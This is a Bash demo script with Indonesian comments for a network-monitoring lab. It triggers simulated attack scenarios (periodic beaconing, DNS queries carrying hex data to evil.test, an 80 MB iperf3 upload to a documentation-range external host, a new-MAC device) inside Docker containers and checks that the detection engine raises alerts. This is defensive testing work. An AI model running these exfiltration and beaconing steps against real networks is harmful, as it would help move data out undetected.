#!/usr/bin/env bash
# 3-attack.sh — jalankan kartu serangan lalu tunggu alert muncul.
#   sudo bash scripts/demo/3-attack.sh              # daftar kartu
#   sudo bash scripts/demo/3-attack.sh beaconing
#   sudo bash scripts/demo/3-attack.sh all           # 4 kartu berurutan
#
# Kartu: beaconing | dns | night | newdevice | all
# Opsi environment:
#   NIGHT_FORCE=1   -> pakai WORK_START/WORK_END override supaya night_upload
#                      bisa didemo siang hari (DICATAT sebagai override).
set -uo pipefail
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

need_root "$@"
need_cmds docker

card="${1:-}"
NIGHT_FORCE="${NIGHT_FORCE:-0}"

usage() {
  cat <<'USAGE'
Kartu yang tersedia:
  beaconing   koneksi HTTP periodik 2 detik ke ext:80            (T1071)
  dns         query hex 60 karakter ke evil.test                  (T1048.003)
  night       kirim 80 MB ke ext:5201 di luar jam kerja            (T1041)
  newdevice   container MAC baru di office -> web                 (T1200)
  all         keempat kartu berurutan

Contoh:
  sudo bash scripts/demo/3-attack.sh beaconing
  sudo NIGHT_FORCE=1 bash scripts/demo/3-attack.sh night
USAGE
}

precondition() {
  local frozen
  frozen="$(docker exec engine python3 -c "
import sqlite3
c=sqlite3.connect('/data/netsumon.sqlite')
r=c.execute(\"select value from meta where key='frozen'\").fetchone()
print('yes' if r and r[0] in ('True','1') else 'no')
" 2>/dev/null | tr -d '\r')"
  if [ "$frozen" != "yes" ]; then
    bad "baseline belum di-freeze — jalankan 2-setup.sh dulu"
    exit 1
  fi
}

wait_alert() {
  # wait_alert <rule> <sebelum> <detik maksimum>
  local rule="$1" before="$2" limit="${3:-30}" i now
  for ((i = 0; i < limit; i++)); do
    sleep 1
    now="$(alert_count)"
    if [ "$now" -gt "$before" ]; then
      printf '\r'
      ok "alert bertambah: $before -> $now"
      return 0
    fi
  done
  printf '\r'
  warn "tidak ada alert baru setelah ${limit}s untuk rule '$rule'"
  return 1
}

run_card() {
  local name="$1"
  case "$name" in
    beaconing)
      step "Kartu BEACONING (T1071)"
      echo "  20 koneksi HTTP tiap 2 detik dari staff -> ext:80"
      docker exec -i -e COUNT=20 -e INTERVAL=2 staff sh < "$ROOT/tests/cards/beaconing.sh"
      ;;
    dns)
      step "Kartu DNS SMUGGLING (T1048.003)"
      echo "  30 query hex 60 karakter dari staff -> evil.test via resolver lab"
      docker exec -i staff python3 - < "$ROOT/tests/cards/dns_smuggling.py"
      ;;
    night)
      step "Kartu NIGHT UPLOAD (T1041)"
      if [ "$NIGHT_FORCE" = "1" ]; then
        warn "override jam: WORK_START=17 WORK_END=23 (sekarang $(date +%H:%M) WIB)"
        echo "  80 MB dari staff -> ext:5201, dideteksi lewat override jam kerja"
        docker exec staff iperf3 -c 203.0.113.81 -p 5201 -n 80M >/dev/null
        engine_cycle detect -e WORK_START=17 -e WORK_END=23
      else
        local hour
        hour="$(date +%H)"
        if [ "$hour" -ge 6 ] && [ "$hour" -lt 22 ]; then
          bad "sekarang $(date +%H:%M) WIB = jam kerja; detektor sengaja diam."
          echo "     Pakai: sudo NIGHT_FORCE=1 bash scripts/demo/3-attack.sh night"
          return 1
        fi
        echo "  80 MB dari staff -> ext:5201 (di luar jam kerja, sah)"
        docker exec staff iperf3 -c 203.0.113.81 -p 5201 -n 80M >/dev/null
        engine_cycle detect
      fi
      ;;
    newdevice)
      step "Kartu NEW DEVICE (T1200)"
      echo "  container MAC baru 02:42:0a:00:be:05 di office -> web:80"
      NEW_MAC=02:42:0a:00:be:05 NEW_IP=192.168.10.88 WAIT=20 \
        bash "$ROOT/tests/cards/new_device.sh"
      ;;
    *)
      bad "kartu tidak dikenal: $name"
      usage
      return 1
      ;;
  esac
}

record_and_report() {
  # record_and_report <rule> <sebelum>
  local rule="$1" before="$2"
  # engine.watch berjalan tiap 10s; beri waktu 2 siklus
  wait_alert "$rule" "$before" 30 || true
  # pastikan file alert sudah ditulis walau watch belum sempat
  engine_cycle detect >/dev/null 2>&1 || true
  sleep 1
  local after
  after="$(alert_count)"
  if [ "$after" -gt "$before" ]; then
    ok "total alert: $after"
  else
    warn "total alert tidak berubah ($after)"
  fi
}

case "$card" in
  ""|-h|--help|help)
    usage
    exit 0
    ;;
  all)
    precondition
    before_all="$(alert_count)"
    for c in beaconing dns night newdevice; do
      before="$(alert_count)"
      run_card "$c" || continue
      record_and_report "$c" "$before"
    done
    step "Ringkasan"
    ok "alert sebelum: $before_all, sesudah: $(alert_count)"
    ;;
  *)
    precondition
    before="$(alert_count)"
    ok "alert sebelum: $before"
    run_card "$card" || exit 1
    record_and_report "$card" "$before"
    ;;
esac

step "Alert saat ini"
show_alerts

echo
echo "Validasi skema:"
echo "  python3 tools/validate_alerts.py data/alerts.jsonl"
echo "Dashboard (di laptop): http://localhost:3001"
echo "Peta tamu (di laptop): http://localhost:3000"
tunnel_hint